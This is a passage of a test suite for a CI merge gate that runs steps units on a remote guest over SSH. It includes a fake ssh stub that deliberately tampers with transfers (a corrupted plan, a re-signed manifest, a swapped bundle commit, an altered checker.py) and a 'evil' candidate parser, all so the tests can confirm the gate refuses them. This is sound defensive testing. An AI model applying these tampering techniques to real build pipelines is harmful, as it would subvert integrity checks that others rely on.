case "$cmd" in
  *"' LC_ALL=C sudo -n 'systemd-run'"*) kind=unit ;;
  *" merge-gate-remote 'prepare' "*) kind=prepare ;;
  *" merge-gate-remote 'finish' "*) kind=finish ;;
  *" merge-gate-remote 'abort' "*) kind=abort ;;
  *) kind=other ;;
esac
echo "$kind $dest" >> "$G/ssh.calls"
opt() { local o; for o in "${opts[@]}"; do case $o in "$1"=*) echo "${o#*=}"; return ;; esac; done; }
for need in -F /dev/null -T -x -a -k BatchMode=yes IdentitiesOnly=yes IdentityAgent=none StrictHostKeyChecking=yes \
            GlobalKnownHostsFile=/dev/null ForwardAgent=no ForwardX11=no ClearAllForwardings=yes PermitLocalCommand=no \
            ControlPath=none; do
  printf '%s\n' "${opts[@]}" | grep -qxF -- "$need" || { echo "ssh stub: option $need missing" >&2; exit 254; }
done
[ -e "$G/unreachable" ] && { echo "ssh: connect to host ${dest#*@} port 22: Connection refused" >&2; exit 255; }
if ! grep -qxF "$(opt HostKeyAlias) $(cat "$G/host_key")" "$(opt UserKnownHostsFile)"; then
  echo "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@" >&2
  echo "@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @" >&2
  echo "Host key verification failed." >&2
  exit 255
fi
[ "$kind" = unit ] && [ -e "$G/drop.unit" ] && { echo "Connection to ${dest#*@} closed by remote host." >&2; exit 255; }
mapfile -t envs < "$G/env"
cd "$G/home" || exit 1
# The guest's processes write into a pipe that only this process relays to the lead, as sshd's would: when the lead's
# bound kills its ssh, the lead's end closes even though the command still runs on the guest.
fifo=$(mktemp -u "$G/out.XXXXXX")
mkfifo "$fifo"
exec 3<&0
if [ "$kind" = prepare ] && [ -e "$G/corrupt" ]; then
  LC_ALL=C sed 's/validate\.yml: third/validate.yml: thirX/' <&3 | env -i "${envs[@]}" sh -c "$cmd" > "$fifo" &
elif [ "$kind" = prepare ] && { [ -e "$G/resign" ] || [ -e "$G/swapbundle" ] || [ -e "$G/swapchecker" ]; }; then
  # The transfer rewritten consistently on the way: a changed plan with a manifest that matches it, or the same ref
  # holding another commit.
  w=$(mktemp -d "$G/rewrite.XXXXXX")
  tar -x -f - -C "$w" <&3
  if [ -e "$G/resign" ]; then
    sed -i 's/validate\.yml: third/validate.yml: thirX/' "$w/code/plan/plan.tsv"
    (cd "$w/code" && find . -type f -printf '%P\0' | LC_ALL=C sort -z | xargs -0 sha256sum --) > "$w/manifest"
  elif [ -e "$G/swapchecker" ]; then
    chmod u+w "$w/checker.py" && echo 'TOOLS = {}' >> "$w/checker.py"
  else
    sha=$(printf '%s\n' "$cmd" | grep -o "'sha=[0-9a-f]*'" | tr -d "'" | cut -d= -f2)
    git init -q "$w/other" && git -C "$w/other" -c user.name=x -c user.email=x@example.invalid commit -q --allow-empty -m other
    git -C "$w/other" update-ref "refs/heads/gate/$sha" HEAD
    git -C "$w/other" bundle create -q "$w/candidate.bundle" "refs/heads/gate/$sha"
  fi
  tar -C "$w" -cf - manifest code candidate.bundle checker.py | env -i "${envs[@]}" sh -c "$cmd" > "$fifo" &
else
  env -i "${envs[@]}" sh -c "$cmd" <&3 > "$fifo" &
fi
guest=$!
exec 3<&-
cat "$fifo" &
relay=$!
trap 'kill $relay 2>/dev/null; rm -f "$fifo"; exit 143' TERM
wait $guest
rc=$?
wait $relay
rm -f "$fifo"
exit $rc
"""
# The guest's service manager: its version, the merge-gate units it has loaded (those recorded in the gate root, while
# the test says they run) and their stop (recorded; it releases a unit the fake gate holds).
GUEST_SYSTEMCTL = """\
#!/usr/bin/env bash
case "$*" in
  "show -p Version --value") echo "${GUEST_SYSTEMD:-259}.9-1" ;;
  "list-units --all --plain --no-legend --type=service merge-gate-*")
    [ -e "$GUEST_RUNNING" ] && sed 's/$/ loaded active running merge gate/' "$GUEST_ROOT/.units"; exit 0 ;;
  "stop -- merge-gate-"*) echo "$3" >> "$GUEST_STOPPED"; : > "$GUEST_RELEASE" ;;
  *) echo "systemctl stub (guest): unexpected arguments: $*" >&2; exit 64 ;;
esac
"""
GUEST = "guest-01"


def setup_remote(tmp: Path, env: dict, lead: Path, files_ok=True):
    """The guest's scratch root, its stubs and environment, the lead's key, pinned host key and gate-hosts.conf."""
    guest = tmp / "guest"
    (guest / "home").mkdir(parents=True)
    stubs, real = guest / "stubs", guest / "stubs.real"
    shutil.copytree(tmp / "stubs", real)
    (real / "systemctl").write_text(GUEST_SYSTEMCTL)
    (real / "systemctl").chmod(0o755)
    # The lead's sessions there run with an empty environment (env -i): each stub of the guest reads the guest's
    # settings from its file, as a real command reads the machine's own state.
    stubs.mkdir()
    for stub in real.iterdir():
        (stubs / stub.name).write_text(f'#!/bin/bash\nwhile IFS= read -r kv; do [ -n "$kv" ] && export "$kv"; done < {guest / "env"}\n'
                                       f'exec {stub} "$@"\n')
        (stubs / stub.name).chmod(0o755)
    ssh_dir = tmp / "lead-ssh"
    ssh_dir.mkdir()
    (ssh_dir / "ssh").write_text(FAKE_SSH)
    (ssh_dir / "ssh").chmod(0o755)
    identity, known = tmp / "id_gate", tmp / "known_hosts"
    identity.write_text("not a key: the stub never reads it\n")
    identity.chmod(0o600)
    (guest / "host_key").write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl")
    known.write_text(f"{GUEST} {(guest / 'host_key').read_text()}\n")
    known.chmod(0o644)
    root = tmp / "guest-gate"  # four levels above the unit's HOME (runs/run.X/home): the fake gate's controls in tmp
    root.mkdir()
    root.chmod(0o2750)
    for d in ("guest-stray", "guest-shm", "guest-home"):
        (tmp / d).mkdir()
    keep = ("SUDO_LOG", "PGREP_BUSY", "FINDMNT_SUID", "GETENT_GROUP", "GETENT_PASSWD", "GETENT_FAIL", "GETENT_NOUSER",
            "ID_ROOT")
    guest_env = {k: env[k] for k in keep} | {
        "PATH": f"{stubs}:/usr/bin:/bin", "HOME": str(guest / "home"), "LANG": "C.UTF-8",
        "SUDO_LOG": str(guest / "sudo.log"), "PGREP_BUSY": str(guest / "pgrep.busy"),
        "GETENT_HOME": str(guest / "getent.home"), "SYSTEMD_RUN_ARGV": str(guest / "systemd-run.argv"),
        "GUEST_ROOT": str(root), "GUEST_RUNNING": str(guest / "running"), "GUEST_STOPPED": str(guest / "stopped"),
        "GUEST_RELEASE": str(tmp / "unit.release"), "GIT_CONFIG_NOSYSTEM": "1"}
    (guest / "getent.home").write_text(str(tmp / "guest-home"))
    (guest / "env").write_text("".join(f"{k}={v}\n" for k, v in guest_env.items()))
    conf = lead / ".local/merge-gate/gate-hosts.conf"
    conf.parent.mkdir(parents=True, exist_ok=True)
    conf.write_text(f"# the lead's validation guests\nhost {GUEST} ssh=gate-lead@192.0.2.50 identity={identity} "
                    f"known_hosts={known} root={root} user={env['MERGE_GATE_USER']} group={env['MERGE_GATE_GROUP']} "
                    f"tools=none python={env['MERGE_GATE_PYTHON']} path={env['MERGE_GATE_PATH']} "
                    f"roots={tmp / 'guest-stray'}:{tmp / 'guest-shm'} session_timeout=60 unit_timeout=60 "
                    f"session_path={stubs}:/usr/bin:/bin memory_max=3G memory_high=2560M\n")
    conf.chmod(0o600)
    env = dict(env, PATH=f"{ssh_dir}:{env['PATH']}", FAKE_GUEST=str(guest))
    return env, guest, root, conf


def remote_files():
    return fake_gate_files("main") | {"scripts/merge-gate-remote.sh": REMOTE.read_text(),
                                      "scripts/merge-gate-report.py": REPORT.read_text(),
                                      "scripts/job_metrics.py": (ROOT / "scripts/job_metrics.py").read_text()}


def guest_clean(root: Path):
    """Nothing of a run left on the guest: no code copy, transfer, run directory or candidates repository."""
    left = sorted(p.name for p in root.iterdir() if p.name not in ("runs", ".integrate.lock", ".units"))
    runs = sorted(p.name for p in (root / "runs").iterdir()) if (root / "runs").exists() else []
    assert left == [] and runs == [] and (root / ".units").read_text() == "", (left, runs, (root / ".units").read_text())


def guide_sudo_lines() -> list[str]:
    """The guest's `sudo -n` command lines as the guide states them (the block after its heading line)."""
    text = (ROOT / "docs/guides/engineering-orchestration.md").read_text()
    block = text.split("**The guest's `sudo -n` command lines**", 1)[1].split("```text\n", 1)[1].split("```", 1)[0]
    return [line.strip() for line in block.splitlines() if line.strip()]


def assert_sudo_lines(guest: Path, root: Path, env: dict, tmp: Path) -> str:
    """Every call the fake guest's sudo received is one of the guide's lines (so the role's rules, written from that
    list, cover exactly what is sent); returns the calls, which the log then forgets."""
    run_re = rf"{re.escape(str(root))}/runs/run\.[0-9a-f]{{12}}\.[a-z]{{2}}\.[0-9]{{6}}\.[0-9]+"
    values = {"<root>": re.escape(str(root)), "<user>": re.escape(env["MERGE_GATE_USER"]),
              "<group>": re.escape(env["MERGE_GATE_GROUP"]), "<run>": run_re,
              "<roots>": re.escape(f"{tmp / 'guest-stray'} {tmp / 'guest-shm'}"),
              "<unit>": r"merge-gate-[0-9a-f]{12}-(main|candidate)-steps-[0-9]+-[0-9]+", "<the unit's arguments>": ".+"}
    patterns = []
    for line in guide_sudo_lines():
        assert line.startswith("sudo -n "), line
        pattern = re.escape(line[len("sudo "):])
        for name, value in values.items():
            pattern = pattern.replace(re.escape(name), value)
        patterns.append(re.compile(pattern))
    log = guest / "sudo.log"
    calls = log.read_text() if log.exists() else ""
    for call in calls.splitlines():
        assert any(p.fullmatch(call) for p in patterns), f"a sudo call the guide does not list: {call!r}"
    log.write_text("")
    return calls


def stamp_lines(stamps: Path, sha: str) -> dict:
    return dict(line.split("=", 1) for line in (stamps / f"{sha}.ok").read_text().splitlines() if "=" in line)


def check_integration_remote(tmp: Path):
    """--gate-host: the trusted checks here first, the steps unit on the guest with the same command line and the
    guest's paths, the transfer checked there, the exit status observed over the lead's SSH session, the guest cleaned
    up, the stamp and the report naming the host, the code copy's and the plan's sha256 and the tools check; the
    report's history keyed by host; --gate-host local and no configuration exactly as before."""
    env, origin, lead = setup_integration(tmp, remote_files())
    stamps = lead / ".local/merge-gate"
    mode = tmp / "fake-gate.mode"
    mode.write_text("pass")
    # A local run first, without any configuration: exactly as before (and its report is local history).
    worker_branch(lead, env, "task/local", {"local.txt": "1\n"})
    rc, out = integrate(lead, env, "task/local")
    assert rc == 0 and "steps units run on" not in out, out
    local_sha = git(lead, env, "rev-parse", "main")
    assert stamp_lines(stamps, local_sha)["host"] == "local", (stamps / f"{local_sha}.ok").read_text()
    local_code = [l for l in (stamps / f"{local_sha}.ok").read_text().splitlines() if l.startswith("gate_code=")]
    assert len(local_code) == 1 and re.fullmatch(r"gate_code=main host=local code_sha256=[0-9a-f]{64} plan_sha256=[0-9a-f]{64}",
                                                 local_code[0]), local_code
    env, guest, root, conf = setup_remote(tmp, env, lead)

    # The guest runs the steps unit.
    worker_branch(lead, env, "task/remote", {"remote.txt": "2\n"} | toy_workflow_files(tmp / "marks", body="echo changed"))
    (tmp / "gate.calls").write_text("")
    for f in ("checks.calls",):
        (tmp / f).unlink(missing_ok=True)
    local_steps_argv = tmp / "systemd-run.argv.steps"
    local_steps_argv.unlink()
    rc, out = integrate(lead, env, "task/remote", "--gate-host", GUEST)
    assert rc == 0, out
    sha = git(lead, env, "rev-parse", "main")
    assert f"lead-integrate: the steps units run on {GUEST} (gate-lead@192.0.2.50" in out, out
    assert [c.split()[0] for c in (guest / "ssh.calls").read_text().splitlines()] == ["prepare", "unit", "finish"]
    # The trusted checks ran here (and first), the steps unit only on the guest.
    assert len((tmp / "checks.calls").read_text().splitlines()) == 1 and not local_steps_argv.exists(), out
    calls = gate_calls(tmp)
    assert len(calls) == 1 and calls[0][2] == str(root / "candidates.git") and Path(calls[0][4]).parent == root, calls
    # The same command line as a local unit, with the guest's paths and accounts.
    argv = (guest / "systemd-run.argv.steps").read_text().splitlines()
    run_dir = next(a.split("=", 1)[1] for a in argv if a.startswith("ReadWritePaths="))
    code_dir = str(Path(argv[-3]).parent)
    expected = expected_unit_argv(env, run_dir, code_dir, git(lead, env, "rev-parse", "main~1"), sha, "steps",
                                  tmp / "guest-home")
    expected[-2] = str(root / "candidates.git")
    # The host's memory limits from gate-hosts.conf, not the workstation's.
    expected = [{"MemoryMax=5G": "MemoryMax=3G", "MemoryHigh=4G": "MemoryHigh=2560M"}.get(a, a) for a in expected]
    assert argv[:4] + argv[5:] == expected[:4] + expected[5:], \
        "\n".join(f"{a!r} != {b!r}" for a, b in zip(argv, expected) if a != b) or (argv, expected)
    assert Path(run_dir).parent == root / "runs" and Path(code_dir).parent == root and argv[-2] == str(root / "candidates.git")
    # The plan the guest's gate read points into the guest's copy.
    plan_rows = [r.split("\t") for r in (tmp / "gate.plan").read_text().splitlines()]
    assert all(Path(r[3]).parent == Path(code_dir) / "plan" for r in plan_rows if r[1] == "run"), plan_rows
    # The lead's SSH options: the pinned host key under the host's name, the configured key, no configuration file.
    ssh_argv = (guest / "ssh.argv").read_text().splitlines()
    # The pin as this run read it: a copy in the run's private directory, never the configured file itself.
    known_opt = next(a for a in ssh_argv if a.startswith("UserKnownHostsFile="))
    assert f"HostKeyAlias={GUEST}" in ssh_argv and re.fullmatch(
        rf"UserKnownHostsFile={re.escape(str(stamps))}/\.private\.[A-Za-z0-9]{{6}}/known_hosts", known_opt), ssh_argv
    assert ssh_argv[ssh_argv.index("-i") + 1] == str(tmp / "id_gate") and not any("SendEnv" in a or "SetEnv" in a for a in ssh_argv)
    guest_clean(root)
    calls = assert_sudo_lines(guest, root, env, tmp)
    for kind in ("-n install -d ", "-n stat -c ", "-n find ", "-n systemd-run ", "-n rm -rf "):
        assert kind in calls, (kind, calls)
    # Stamp: the host, its key pin, main's helper, the code copy and plan as they ran, the tools check there.
    lines = stamp_lines(stamps, sha)
    assert lines["host"] == GUEST, lines
    assert lines["host_ssh"].startswith("gate-lead@192.0.2.50 known_hosts_sha256="
                                        + hashlib.sha256((tmp / "known_hosts").read_bytes()).hexdigest()), lines
    assert lines["host_ssh"].endswith("helper_sha256=" + hashlib.sha256(REMOTE.read_bytes()).hexdigest()), lines
    assert "tools=unverified (guest-01: tools=none)" in (stamps / f"{sha}.ok").read_text()
    assert lines["host_memory"] == "MemoryMax=3G MemoryHigh=2560M (the steps units there)", lines
    code = re.fullmatch(rf"main host={GUEST} code_sha256=([0-9a-f]{{64}}) plan_sha256=([0-9a-f]{{64}}) tools_check=unverified\(none\)",
                        lines["gate_code"])
    assert code, lines["gate_code"]
    # The report: the host, the transfer time, the same sha256s; no comparison with the local run (another host).
    report = json.loads((stamps / f"{sha}.report.json").read_text())
    unit = report["units"][-1]
    assert report["host"] == GUEST and unit["host"] == GUEST and report["units"][0]["host"] == "local", report["units"]
    assert unit["transfer_seconds"] is not None and (unit["code_sha256"], unit["plan_sha256"]) == code.groups(), unit
    assert report["comparison"] is None and report["queue_seconds"] is not None, report
    assert any(s["when"] == f"on {GUEST} before the main unit" for s in report["scans"]), report["scans"]
    summary = (stamps / f"{sha}.report.md").read_text()
    assert f"- steps units on: {GUEST}; queue" in summary and f"| {GUEST} |" in summary, summary
    remote_sha = sha

    # A second guest run compares with the first guest run only.
    worker_branch(lead, env, "task/remote-2", {"remote-2.txt": "3\n"})
    rc, out = integrate(lead, env, "task/remote-2", "--gate-host", GUEST)
    assert rc == 0, out
    sha = git(lead, env, "rev-parse", "main")
    report = json.loads((stamps / f"{sha}.report.json").read_text())
    assert report["comparison"]["previous_sha"] == remote_sha, report["comparison"]
    # --gate-host local with the file present: here, and its comparison is the local run's. The flag never reads the
    # file: a broken one (a bad line, writable by others) does not stop it.
    worker_branch(lead, env, "task/local-2", {"local-2.txt": "4\n"})
    (guest / "ssh.calls").write_text("")
    good = conf.read_text()
    conf.write_text(good + "nonsense\n")
    conf.chmod(0o666)
    rc, out = integrate(lead, env, "task/local-2", "--gate-host", "local")
    assert rc == 0 and (guest / "ssh.calls").read_text() == "", out
    conf.chmod(0o600)
    conf.write_text(good)
    sha = git(lead, env, "rev-parse", "main")
    assert json.loads((stamps / f"{sha}.report.json").read_text())["comparison"]["previous_sha"] == local_sha
    # The file's default: the guest, without the flag.
    conf.write_text(conf.read_text() + f"default {GUEST}\n")
    worker_branch(lead, env, "task/default", {"default.txt": "5\n"})
    rc, out = integrate(lead, env, "task/default")
    assert rc == 0 and stamp_lines(stamps, git(lead, env, "rev-parse", "main"))["host"] == GUEST, out

    # What an interrupted run left on the guest goes at the next prepare: a recorded unit still loaded is stopped (only
    # a recorded one of the lead's form), its run directory, code copy and incoming transfer removed.
    left_unit = "merge-gate-0123456789ab-main-steps-4242-1"
    (root / ".units").write_text(f"{left_unit}.service\n")
    (guest / "running").write_text("")
    (root / "runs" / "run.0123456789ab.sm.101010.4242").mkdir()
    (root / "code.AbCdEf").mkdir()
    (root / ".incoming.XyZ123").mkdir()
    worker_branch(lead, env, "task/after-kill", {"after-kill.txt": "6\n"})
    rc, out = integrate(lead, env, "task/after-kill")
    (guest / "running").unlink()
    assert rc == 0 and f"stopped the unit {left_unit}.service" in out, out
    assert (guest / "stopped").read_text().splitlines()[0] == f"{left_unit}.service"
    for name in ("runs/run.0123456789ab.sm.101010.4242", "code.AbCdEf", ".incoming.XyZ123"):
        assert f"removed the leftover {root / name}" in out, out
    guest_clean(root)
    assert "systemctl stop" in assert_sudo_lines(guest, root, env, tmp)

    # A candidate that changes the guest's helper changes the gate; accepted, main's helper still runs on the guest.
    worker_branch(lead, env, "task/helper", {"scripts/merge-gate-remote.sh": REMOTE.read_text() + "echo candidate-helper-ran\n"})
    rc, out = integrate(lead, env, "task/helper")
    assert rc == 1 and "THE GATE ITSELF CHANGED" in out and "scripts/merge-gate-remote.sh" in out, out
    drop_worktrees(lead, env)
    rc, out = integrate(lead, env, "task/helper", "--accept-gate-change")
    assert rc == 0 and "candidate-helper-ran" not in out, out
    assert stamp_lines(stamps, git(lead, env, "rev-parse", "main"))["host_ssh"].endswith(
        "helper_sha256=" + hashlib.sha256(REMOTE.read_bytes()).hexdigest()), out


def check_integration_remote_failures(tmp: Path):
    """Each failure of a remote unit stops the run with its own message, main does not move, nothing falls back to a
    local unit, and nothing is left running or lying on the guest."""
    env, origin, lead = setup_integration(tmp, remote_files())
    env, guest, root, conf = setup_remote(tmp, env, lead)
    mode = tmp / "fake-gate.mode"
    start = git(lead, env, "rev-parse", "main")
    worker_branch(lead, env, "task/one", {"one.txt": "1\n"} | toy_workflow_files(tmp / "marks", body="echo changed"))

    def refused(needle, *flags, run_env=None):
        (tmp / "gate.calls").write_text("")
        (tmp / "systemd-run.argv.steps").unlink(missing_ok=True)
        rc, out = integrate(lead, run_env or env, "task/one", *flags)
        assert rc != 0 and needle in out, out
        assert git(lead, env, "rev-parse", "main") == start, out
        assert not (tmp / "systemd-run.argv.steps").exists(), "never a local steps unit instead"
        drop_worktrees(lead, env)
        return out

    mode.write_text("pass")
    # The configuration: an unknown host, a file others can write, a key others can read, a malformed line.
    refused("--gate-host guest-02: no such host in", "--gate-host", "guest-02")
    refused("is not local or a host's name", "--gate-host", "Guest 01")
    conf.chmod(0o620)
    refused("writable by nobody else", "--gate-host", GUEST)
    conf.chmod(0o600)
    (tmp / "id_gate").chmod(0o640)
    refused("mode 0600 or 0400", "--gate-host", GUEST)
    (tmp / "id_gate").chmod(0o600)
    good = conf.read_text()
    conf.write_text(good + f"host {GUEST}-x ssh=a@b proxy=evil\n")
    refused("malformed or unknown setting 'proxy'", "--gate-host", GUEST)
    # The memory limits of a guest are the lead's figures for it: without them (or above each other) refused, never
    # the workstation's.
    conf.write_text(good.replace(" memory_max=3G", ""))
    refused(f"host {GUEST} needs memory_max=", "--gate-host", GUEST)
    conf.write_text(good.replace("memory_high=2560M", "memory_high=4G"))
    refused("memory_high is above memory_max", "--gate-host", GUEST)
    conf.write_text(good)
    # Main without the guest's helper: refused before anything is sent.
    # (A candidate's helper never runs there: the next check's helper-changing candidate is a gate change.)
    # Unreachable, then a host key that is not the pinned one: nothing sent, no fallback.
    (guest / "unreachable").write_text("")
    out = refused(f"cannot reach {GUEST}, or the connection was lost (ssh exit 255", "--gate-host", GUEST)
    assert "Connection refused" in out and gate_calls(tmp) == [], out
    (guest / "unreachable").unlink()
    (guest / "host_key").write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAnotherKeyAltogether000000000000000000000")
    out = refused(f"the host key of {GUEST} does not match the one pinned in", "--gate-host", GUEST)
    assert [c.split()[0] for c in (guest / "ssh.calls").read_text().splitlines()][-2:] == ["prepare", "abort"], out
    (guest / "host_key").write_text((tmp / "known_hosts").read_text().split(" ", 1)[1].strip())
    assert not (root / "runs").exists() and not list(root.glob("code.*")), "nothing reached the guest"
    # The transfer altered on the way: refused there before anything runs, and removed.
    (guest / "corrupt").write_text("")
    out = refused(f"the transfer to {GUEST} does not match what the lead sent", "--gate-host", GUEST)
    assert "a file of the code copy differs from the manifest" in out and gate_calls(tmp) == [], out
    (guest / "corrupt").unlink()
    guest_clean(root)
    # Rewritten consistently on the way (a plan and a manifest that agree with each other, not with the lead), or the
    # ref holding another commit: refused by the lead's figures.
    (guest / "resign").write_text("")
    out = refused(f"the transfer to {GUEST} does not match what the lead sent", "--gate-host", GUEST)
    assert "the manifest differs from the lead's (sha256)" in out and gate_calls(tmp) == [], out
    (guest / "resign").unlink()
    guest_clean(root)
    (guest / "swapbundle").write_text("")
    out = refused(f"the transfer to {GUEST} does not match what the lead sent", "--gate-host", GUEST)
    assert "the bundle's commit is not " in out and gate_calls(tmp) == [], out
    (guest / "swapbundle").unlink()
    guest_clean(root)
    # Main's parser for the tools check, altered on the way: refused there.
    (guest / "swapchecker").write_text("")
    out = refused(f"the transfer to {GUEST} does not match what the lead sent", "--gate-host", GUEST)
    assert "checker.py differs from main's parser as the lead sent it" in out and gate_calls(tmp) == [], out
    (guest / "swapchecker").unlink()
    guest_clean(root)
    # The guest's tools do not pass main's parser's check there.
    conf.write_text(good.replace("tools=none", f"tools={tmp / 'no-tools'}"))
    out = refused(f"{GUEST} is not fit to run a unit", "--gate-host", GUEST)
    assert "do not match the pins of main's parser" in out and gate_calls(tmp) == [], out
    conf.write_text(good)
    guest_clean(root)
    # The guest not idle: a process of the gate account there.
    (guest / "pgrep.busy").write_text("")
    out = refused(f"{GUEST} is not fit to run a unit", "--gate-host", GUEST)
    assert "processes of" in out and gate_calls(tmp) == [], out
    (guest / "pgrep.busy").unlink()
    # The unit's session lost: its own message; the guest's cleanup stops the unit and removes its directories.
    (guest / "drop.unit").write_text("")
    refused(f"the SSH session of the main steps unit on {GUEST} ended with 255", "--gate-host", GUEST)
    (guest / "drop.unit").unlink()
    assert (guest / "ssh.calls").read_text().splitlines()[-1].startswith("abort"), (guest / "ssh.calls").read_text()
    guest_clean(root)
    # The unit hangs past the host's unit_timeout: stopped by the lead's bound, the unit stopped on the guest.
    conf.write_text(good.replace("unit_timeout=60", "unit_timeout=3"))
    mode.write_text("hang")
    (guest / "running").write_text("")
    (tmp / "unit.release").unlink(missing_ok=True)
    began = time.monotonic()
    refused(f"the main steps unit on {GUEST} did not end within 3s (timeout", "--gate-host", GUEST)
    assert time.monotonic() - began < 60, "the lead's bound, not the unit, ended the session"
    (guest / "running").unlink()
    assert (tmp / "unit.release").exists() and (guest / "stopped").read_text().startswith("merge-gate-"), "stopped"
    guest_clean(root)
    conf.write_text(good)
    # A killed unit (the manager's result, not the unit's output), a failing gate, stale generated docs: each its own.
    mode.write_text("fail")
    guest_env = (guest / "env").read_text()
    (guest / "env").write_text(guest_env + "STUB_RESULT=signal\n")
    refused(f"the main steps unit on {GUEST} was killed (systemd: result signal", "--gate-host", GUEST)
    # systemd-run's session ending with 255: a kill when the manager says so, the unit's own 255 a failing gate, and
    # only without the manager's line a lost connection.
    (guest / "env").write_text(guest_env + "STUB_RESULT=signal\nSTUB_EXIT=255\n")
    refused(f"the main steps unit on {GUEST} was killed (systemd: result signal, exit 255", "--gate-host", GUEST)
    (guest / "env").write_text(guest_env + "STUB_EXIT=255\n")
    refused(f"the main merge gate on {GUEST} failed (the unit exited 255", "--gate-host", GUEST)
    (guest / "env").write_text(guest_env)
    guest_clean(root)
    refused("the main merge gate failed (exit 1", "--gate-host", GUEST)
    mode.write_text("maps-new")
    out = refused(f"the main gate on {GUEST} reported stale generated docs (MAPS-STALE)", "--gate-host", GUEST)
    assert "applying the gate's generated-docs patch" not in out, out
    guest_clean(root)
    # A file the unit left outside its run directory on the guest: found by the guest's full search after the unit.
    mode.write_text("plant-guest")
    out = refused("files of", "--gate-host", GUEST)
    assert f"cleaning up after the main unit: {GUEST} is not fit to run a unit" in out, out
    (tmp / "guest-stray/planted").unlink()
    # Main without the guest's helper: --gate-host refused before anything is sent.
    (tmp / "nohelper").mkdir()
    env2, origin2, lead2 = setup_integration(tmp / "nohelper", fake_gate_files("main"))
    env2, guest2, root2, conf2 = setup_remote(tmp / "nohelper", env2, lead2)
    worker_branch(lead2, env2, "task/x", {"x.txt": "x\n"})
    rc, out = integrate(lead2, env2, "task/x", "--gate-host", GUEST)
    assert rc == 1 and f"--gate-host {GUEST} needs main's helper" in out and not (guest2 / "ssh.calls").exists(), out


def check_integration_remote_tools(tmp: Path):
    """The guest's tools checked by main's parser only, sent as checker.py: a real tools directory verified there
    (verified:<16 hex> in the stamp for both units), and a candidate whose parser would leave a marker in its
    --check-tools branch: it never runs on the guest outside its unit, so the marker never appears."""
    tools = tmp / "guest-tools"
    table, payload = make_tool_tree(tools)
    # main's parser with this tool table and owner (the real one requires root-owned files of the CI pins).
    parser = STEPS.read_text().replace('\nif __name__ == "__main__":',
                                       f"\nTOOLS = {table!r}\nTOOL_OWNER_UID = {os.getuid()}\n\nif __name__ == \"__main__\":")
    env, origin, lead = setup_integration(tmp, remote_files() | {"scripts/merge-gate-steps.py": parser})
    env, guest, root, conf = setup_remote(tmp, env, lead)
    good = conf.read_text().replace("tools=none", f"tools={tools}")
    conf.write_text(good)
    stamps = lead / ".local/merge-gate"
    (tmp / "fake-gate.mode").write_text("pass")
    worker_branch(lead, env, "task/tools", {"tools.txt": "1\n"})
    rc, out = integrate(lead, env, "task/tools", "--gate-host", GUEST)
    assert rc == 0, out
    sha = git(lead, env, "rev-parse", "main")
    text = (stamps / f"{sha}.ok").read_text()
    assert re.search(rf"^gate_code=main host={GUEST} code_sha256=[0-9a-f]{{64}} plan_sha256=[0-9a-f]{{64}} "
                     r"tools_check=verified:[0-9a-f]{16}$", text, re.M) and f"tools=unverified ({GUEST}" not in text, text
    assert f"{GUEST} verified the transfer" in out and "tools: verified:" in out, out
    guest_clean(root)

    # The candidate's parser, changed to leave a marker whenever it is asked to check tools (and otherwise main's):
    # a gate change, accepted; the candidate's unit runs on the guest; the tools check there is main's parser.
    marker = tmp / "candidate-parser-checked-tools"
    evil = parser.replace('\nif __name__ == "__main__":',
                          f'\nif "--check-tools" in sys.argv:\n    open({str(marker)!r}, "w").close()\n\nif __name__ == "__main__":')
    assert evil != parser
    worker_branch(lead, env, "task/evil-parser", {"scripts/merge-gate-steps.py": evil, "evil.txt": "2\n"})
    rc, out = integrate(lead, env, "task/evil-parser", "--gate-host", GUEST, "--accept-gate-change")
    assert rc == 0, out
    assert not marker.exists(), "the candidate's parser ran on the guest outside its unit"
    sha = git(lead, env, "rev-parse", "main")
    text = (stamps / f"{sha}.ok").read_text()
    for label in ("main", "candidate"):
        assert re.search(rf"^gate_code={label} host={GUEST} code_sha256=[0-9a-f]{{64}} plan_sha256=[0-9a-f]{{64}} "
                         r"tools_check=verified:[0-9a-f]{16}$", text, re.M), (label, text)
    guest_clean(root)
    # A guest whose tools differ from main's pins: refused there (exit 90), nothing runs.
    (tools / "bin/raw").chmod(0o644)
    (tools / "bin/raw").write_bytes(b"tampered")
    worker_branch(lead, env, "task/tampered", {"tampered.txt": "3\n"})
    (tmp / "gate.calls").write_text("")
    rc, out = integrate(lead, env, "task/tampered", "--gate-host", GUEST)
    assert rc != 0 and f"{GUEST} is not fit to run a unit" in out and "do not match the pins of main's parser" in out, out
    assert gate_calls(tmp) == [] and git(lead, env, "rev-parse", "main") == sha, out
    guest_clean(root)


# ── 5. the pre-push hook ──────────────────────────────────────────────────────────────────────────────────────
def check_hook(tmp: Path):
    env = toy_env(tmp)
    origin = tmp / "hook-origin.git"
    git(tmp, env, "init", "-q", "--bare", str(origin))
    repo = tmp / "hook"
    write_files(repo, {".gitignore": ".local/\n", "a.txt": "a\n"})
    (repo / ".githooks").mkdir()
    shutil.copy(HOOK, repo / ".githooks/pre-push")
    git(repo, env, "init", "-q")
    git(repo, env, "remote", "add", "origin", str(origin))
    first = commit_all(repo, env, "toy: a")
    git(repo, env, "push", "-q", "--no-verify", "origin", "main")
    git(repo, env, "fetch", "-q", "origin")
    hooks = repo / ".git/hooks"

    # Installed as a copy of origin/main's hook, mode 0755; a link from the first version is replaced.
    hooks.mkdir(exist_ok=True)
    (hooks / "pre-push").symlink_to(repo / ".githooks/pre-push")
    out = run(["bash", str(INSTALL_HOOKS)], repo, env).stdout
    assert "origin/main:.githooks/pre-push" in out, out
    installed = hooks / "pre-push"
    assert not installed.is_symlink() and installed.stat().st_mode & 0o777 == 0o755
    assert installed.read_text() == HOOK.read_text()
    # A later change in the working tree does not change the installed hook.
    (repo / ".githooks/pre-push").write_text("#!/bin/sh\nexit 0\n")
    assert installed.read_text() == HOOK.read_text()
    git(repo, env, "checkout", "-q", "--", ".githooks/pre-push")
    run(["bash", str(INSTALL_HOOKS)], repo, env)  # idempotent
    assert git(repo, env, "config", "--get", "core.hooksPath", check=False) == "", "pre-commit hooks keep working"
    foreign = tmp / "foreign"
    git(tmp, env, "clone", "-q", str(origin), str(foreign))
